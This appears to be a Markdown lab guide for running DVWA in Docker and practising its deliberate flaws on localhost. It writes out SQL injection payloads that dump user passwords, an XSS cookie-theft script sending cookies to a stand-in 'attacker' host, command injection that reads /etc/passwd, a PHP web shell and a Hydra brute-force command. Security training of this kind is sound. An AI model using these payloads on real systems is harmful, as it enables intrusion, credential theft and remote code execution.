# 🔓 DVWA (Damn Vulnerable Web Application)

Detailed guide for running and using DVWA in the Docker lab.

---

## Overview

| Property | Value |
|---|---|
| **Purpose** | Practice classic web application vulnerabilities |
| **Container Name** | `dvwa` |
| **Image** | `vulnerables/web-dvwa` |
| **Port** | `8080` |
| **URL** | [http://localhost:8080](http://localhost:8080) |
| **Credentials** | `admin` / `password` |

---

## Installation

### Pull the Image

```bash
docker pull vulnerables/web-dvwa
```

### Run the Container

```bash
docker run -d --name dvwa -p 8080:80 vulnerables/web-dvwa
```

### Start / Stop

```bash
docker start dvwa
docker stop dvwa
```

---

## First-Time Setup

1. Open [http://localhost:8080](http://localhost:8080)
2. Login with `admin` / `password`
3. Click **Create / Reset Database**
4. Re-login after database creation

---

## Security Levels

DVWA has configurable security levels:

| Level | Description |
|---|---|
| **Low** | No security controls — ideal for learning |
| **Medium** | Basic input validation |
| **High** | Advanced security controls |
| **Impossible** | Fully secure — reference implementation |

Change the level via **DVWA Security** in the left menu.

---

## Vulnerability Labs

### SQL Injection

**Purpose:** Extract data from the database by injecting SQL queries.

```text
Location: SQL Injection page
Security Level: Low

# Test input
1' OR '1'='1

# Extract version
1' UNION SELECT null, version()#

# Extract users
1' UNION SELECT user, password FROM users#
```

---

### Cross-Site Scripting (XSS) — Reflected

**Purpose:** Inject JavaScript that executes in the victim's browser.

```text
Location: XSS (Reflected) page
Security Level: Low

# Basic test
<script>alert('XSS')</script>

# Cookie theft
<script>document.location='http://attacker/?c='+document.cookie</script>
```

---

### XSS — Stored

**Purpose:** Persistently inject JavaScript into the application.

```text
Location: XSS (Stored) page
Security Level: Low

# Enter in the Message field
<script>alert('Stored XSS')</script>
```

---

### Command Injection

**Purpose:** Execute OS commands through the application.

```text
Location: Command Injection page
Security Level: Low

# Basic command injection
127.0.0.1; id
127.0.0.1; cat /etc/passwd
127.0.0.1; ls -la
```

---

### File Upload

**Purpose:** Upload malicious files to the server.

```text
Location: File Upload page
Security Level: Low

# Create a PHP shell
<?php system($_GET['cmd']); ?>

# Save as shell.php and upload
# Access: http://localhost:8080/hackable/uploads/shell.php?cmd=id
```

---

### Brute Force

**Purpose:** Demonstrate password cracking against the login form.

```bash
# Using Hydra
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  localhost -s 8080 http-get-form \
  "/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=<SESSION_ID>; security=low"
```

---

## Use Cases

| Vulnerability | OWASP Category | Skill Practiced |
|---|---|---|
| SQL Injection | A03:2021 Injection | Database extraction, authentication bypass |
| XSS (Reflected) | A03:2021 Injection | Client-side attacks, session hijacking |
| XSS (Stored) | A03:2021 Injection | Persistent attacks, social engineering |
| Command Injection | A03:2021 Injection | OS command execution, privilege escalation |
| File Upload | A04:2021 Insecure Design | Web shell deployment, RCE |
| Brute Force | A07:2021 Auth Failures | Password attacks, credential stuffing |
| CSRF | A01:2021 Broken Access Control | Cross-site request forgery |
| File Inclusion | A03:2021 Injection | LFI/RFI, path traversal |

---

[← Back to README](../README.md) · [Next: Juice Shop →](Juice-Shop.md)
